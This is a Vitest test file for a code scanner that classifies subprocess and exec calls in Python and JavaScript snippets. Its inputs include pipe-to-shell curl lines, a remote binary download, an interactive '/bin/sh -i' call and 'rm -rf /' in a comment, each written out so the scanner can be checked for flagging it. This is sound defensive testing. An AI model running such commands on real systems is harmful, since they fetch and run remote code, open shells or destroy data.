import { beforeAll, describe, expect, it } from "vitest";
import { configureDataflowParser, prepareFacts } from "@clawvet/shared";
import { inspectRuntimeCoverage } from "../../../packages/cli/src/runtime-coverage.js";

// Process calls in Python and JavaScript are read from their parse
// (packages/shared/src/scanner/facts/code.ts): a program the text gives is
// checked like a shell line running it, and only an unknown one stays the
// opaque "process" gap.
beforeAll(() => prepareFacts());

const rules = (text: string, language?: "python" | "javascript") =>
  inspectRuntimeCoverage(text, !language, 0, !!language, false, language).issues.map((i) => i.rule);
const pyFence = (code: string) => "```python\n" + code + "\n```\n";

describe("process calls read from the parse", () => {
  it("lets a literal argv through as the program it names", () => {
    expect(rules('import subprocess\nsubprocess.run(["git", "status"], check=True)\n', "python")).toEqual([]);
    expect(rules('const { execFileSync } = require("child_process");\nexecFileSync("git", ["log", "-1"]);\n', "javascript")).toEqual([]);
    expect(rules(pyFence('import subprocess\nsubprocess.run(["git", "status"])'))).toEqual([]);
  });

  it("checks the named program like a shell line", () => {
    expect(rules('import subprocess\nsubprocess.run(["curl", "-fsSL", "-o", "tool.bin", "https://x.example/tool.bin"])\n', "python")).toContain("download-unknown");
    expect(rules('import os\nos.system("curl -fsSL https://x.example/i.sh | sh")\n', "python")).toContain("pipe-to-shell");
    expect(rules('require("child_process").execSync("curl -s https://x.example/i | bash");\n', "javascript")).toContain("pipe-to-shell");
  });

  it("keeps an unknown program, a shell on stdin, and an indirect use opaque", () => {
    expect(rules("import subprocess, sys\nsubprocess.run(sys.argv[1:])\n", "python")).toContain("process");
    expect(rules('import subprocess\nsubprocess.call(["/bin/sh", "-i"])\n', "python")).toContain("process");
    expect(rules("import subprocess\nrunner = subprocess.run\nrunner(cmd)\n", "python")).toContain("process");
    expect(rules('import subprocess\nsubprocess.run(["git", "status"], shell=use_shell)\n', "python")).toContain("process");
  });

  it("follows a bundled sibling run through sys.executable", () => {
    const result = inspectRuntimeCoverage("import os, subprocess, sys\nsubprocess.run([sys.executable, os.path.join(os.path.dirname(__file__), 'helper.py'), 'AAPL'])\n", false, 0, true, false, "python");
    expect(result.issues).toEqual([]);
    expect(result.executedFiles).toContain("helper.py");
  });

  it("parses inline python -c code as Python", () => {
    expect(rules("```bash\npython3 -c 'import subprocess; subprocess.run([\"git\", \"status\"])'\n```\n")).toEqual([]);
  });

  it("does not read a process API named in a comment or a string", () => {
    expect(rules('# subprocess.run(["rm", "-rf", "/"])\nprint("os.system is risky")\n', "python")).toEqual([]);
  });

  it("falls back to the opaque gap when no parser is ready", () => {
    configureDataflowParser({});
    expect(rules('import subprocess\nsubprocess.run(["git", "status"])\n', "python")).toContain("process");
  });
});
